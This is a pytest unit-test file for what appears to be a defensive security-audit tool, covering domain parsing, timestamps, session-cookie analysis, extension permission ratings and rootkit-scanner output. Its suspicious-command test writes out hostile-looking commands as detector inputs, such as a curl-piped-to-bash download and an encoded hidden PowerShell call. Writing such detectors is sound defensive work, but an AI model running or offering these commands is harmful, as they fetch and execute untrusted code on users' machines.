"""Unit tests for parsing/heuristics. Run: .venv/bin/python -m pytest -q"""
from datetime import datetime, timedelta, timezone

from seccon.checks.browser_extensions import _rate
from seccon.checks.browser_sessions import analyse
from seccon.checks.root_audit import _sections
from seccon.models import CheckResult
from seccon.util import chrome_time, site_of, suspicious_reasons, unix_time


def test_site_of():
    assert site_of("www.instagram.com") == "instagram.com"
    assert site_of(".accounts.google.com") == "google.com"
    assert site_of("https://login.live.com/x?y") == "live.com"
    assert site_of("shop.example.co.uk") == "example.co.uk"
    assert site_of("192.168.1.1") == "192.168.1.1"


def test_times():
    assert chrome_time(13_300_000_000_000_000).year == 2022
    assert unix_time(1_700_000_000).year == 2023          # seconds
    assert unix_time(1_700_000_000_000).year == 2023      # milliseconds
    assert unix_time(1_700_000_000_000_000).year == 2023  # microseconds
    assert chrome_time(0) is None


def test_suspicious_commands():
    assert suspicious_reasons("curl -s http://x.y/a.sh | bash")
    assert suspicious_reasons("echo aGk= | base64 -d | sh")
    assert suspicious_reasons("powershell -w hidden -enc SQBFAFgA")
    assert suspicious_reasons(r"C:\Users\me\AppData\Local\Temp\x.exe")
    assert not suspicious_reasons("/usr/bin/gnome-software --gapplication-service")
    assert not suspicious_reasons(r'"C:\Program Files\Spotify\Spotify.exe" --autostart')


def test_session_analysis():
    future = datetime.now(timezone.utc) + timedelta(days=300)
    rows = [
        (".instagram.com", "sessionid", future, True, None),
        (".instagram.com", "csrftoken", future, True, None),
        (".example.org", "remember_token", future, True, None),
        (".tracker.net", "_ga", future, True, None),
        (".shop.net", "session", None, False, None),  # session-only cookie, ignored
    ]
    out = {s["site"]: s for s in analyse(rows)}
    assert out["instagram.com"]["confidence"] == "known"
    assert out["example.org"]["confidence"] == "likely"
    assert "tracker.net" not in out and "shop.net" not in out


def test_extension_rating():
    assert _rate(["storage"], [], False, False)[0] == "info"
    assert _rate([], ["<all_urls>"], False, False)[0] == "low"
    assert _rate(["cookies"], ["<all_urls>"], False, False)[0] == "medium"
    assert _rate([], [], True, False)[0] == "high"


def test_root_audit_sections():
    text = "@@@SECTION rkhunter\nWarning: x\n@@@RC 1\n@@@SECTION chkrootkit\n@@@MISSING\n@@@SECTION lynis\n  Hardening index : 64 [###]\n@@@RC 0\n@@@END\n"
    s = _sections(text)
    assert s["rkhunter"]["rc"] == 1 and "Warning: x" in s["rkhunter"]["output"]
    assert s["chkrootkit"]["missing"]
    from seccon.checks.root_audit import _lynis
    r = CheckResult()
    assert _lynis(s["lynis"], r)["index"] == 64
